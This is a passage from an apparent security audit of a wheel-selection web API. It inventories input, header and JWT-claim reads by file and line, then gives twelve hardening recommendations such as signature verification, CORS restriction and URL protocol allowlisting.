| `api/wheel_participant.py` | 229 | `body.get('hidden', False)` | `bool()` — type confusion |
| `api-v2/wheel_operations.py` | 185 | `body.get('wheel_name')` | Non-empty, max 100 chars |
| `api-v2/wheel_operations.py` | 195 | `body.get('description', '')` | Max 500 chars |
| `api-v2/wheel_operations.py` | 199 | `body.get('settings', {})` | Dict, validated keys |
| `api-v2/wheel_operations.py` | 410 | `body.get('reason', 'Manual reset')` | Optional string |
| `api-v2/participant_operations.py` | 210 | `body.get('participant_name')` | Non-empty, max 100, unique |
| `api-v2/participant_operations.py` | 213 | `body.get('participant_url', '')` | Max 500, **no protocol check** |
| `api-v2/participant_operations.py` | 217 | `body.get('weight', 1.0)` | Float 0-100 |
| `api-v2/participant_operations.py` | 459 | `body.get('reason', '')` | Optional string |
| `api-v2/participant_operations.py` | 467 | `body.get('hidden', False)` | Boolean (v2 handles correctly) |
| `api-v2/selection_algorithms.py` | 212 | `body.get('apply_changes', False)` | Boolean |
| `api-v2/wheel_group_management.py` | 920-925 | `body.get('wheel_group_name')`, `admin_user.*` | Non-empty strings |
| `api-v2/wheel_group_management.py` | 477-487 | `body.get('email')`, `body.get('username')`, `body.get('role')` | Non-empty, role validated |

### Authorization Header Reads
| File | Line | Code |
|---|---|---|
| `api-v2/api_gateway_authorizer.py` | 148 | `event.get('authorizationToken', '')` |
| `api-v2/wheel_group_middleware.py` | 130 | `headers.get('Authorization') or headers.get('authorization', '')` |

### JWT Claim Reads (from decoded token)
| File | Line | Claim |
|---|---|---|
| `api-v2/api_gateway_authorizer.py` | 167 | `payload.get('email')` |
| `api-v2/api_gateway_authorizer.py` | 173 | `payload.get('custom:deployment_admin')` |
| `api-v2/api_gateway_authorizer.py` | 179 | `payload.get('sub')` |
| `api-v2/wheel_group_middleware.py` | 165-167 | `payload.get('sub')`, `payload.get('email')`, `payload.get('name')` |
| `api-v2/wheel_group_middleware.py` | 180 | `payload.get('custom:deployment_admin')` |

---

## Hardening Recommendations

1. **Centralized Query Parsing:** Remove `scan(**parameters)` in v1. All endpoints should use explicit, validated parameter extraction. Never pass user input as `**kwargs` to database operations.

2. **JWT Signature Verification:** Implement proper RS256 signature verification using Cognito's JWKS endpoint. Cache the JWKS keys with a TTL. Use a battle-tested library like PyJWT.

3. **CORS Restriction:** Replace `Access-Control-Allow-Origin: *` with the actual frontend domain from an environment variable. Add `Vary: Origin` to all responses.

4. **URL Protocol Allowlisting:** Validate all user-supplied URLs (participant URLs) against an allowlist of safe protocols (`http`, `https`) on both backend and frontend.

5. **Safe Redirect/Public Path Matching:** Replace substring matching (`'/config' in path`) with exact path matching against a set of known public paths.

6. **Error Response Sanitization:** Never return `str(e)` or `traceback.format_exc()` in HTTP responses. Log details server-side; return generic messages to clients.

7. **Cache Headers:** Add `Cache-Control: private, no-cache, no-store, must-revalidate` and `Vary: Authorization` to all authenticated API responses.

8. **Per-Resource IAM Policies:** Generate method-specific and path-specific IAM policies in the authorizer based on user role, instead of wildcard `/*/*`.

9. **Deployment Admin Verification:** Always verify deployment admin status against a database record or Cognito group membership, not just JWT claims.

10. **Rate Limiting:** Add API Gateway throttling and/or WAF rate-based rules, especially on unauthenticated endpoints like `create-public`.

11. **Content Security Policy:** Add CSP headers to the frontend HTML to prevent inline script execution and restrict resource loading origins.

12. **Logging Hygiene:** Audit all `logger.error` and `logger.warning` calls to ensure they don't log sensitive data (tokens, passwords, full request bodies). The `api-v2/deployment_admin_operations.py:97-100` logs available context keys which could aid attackers.
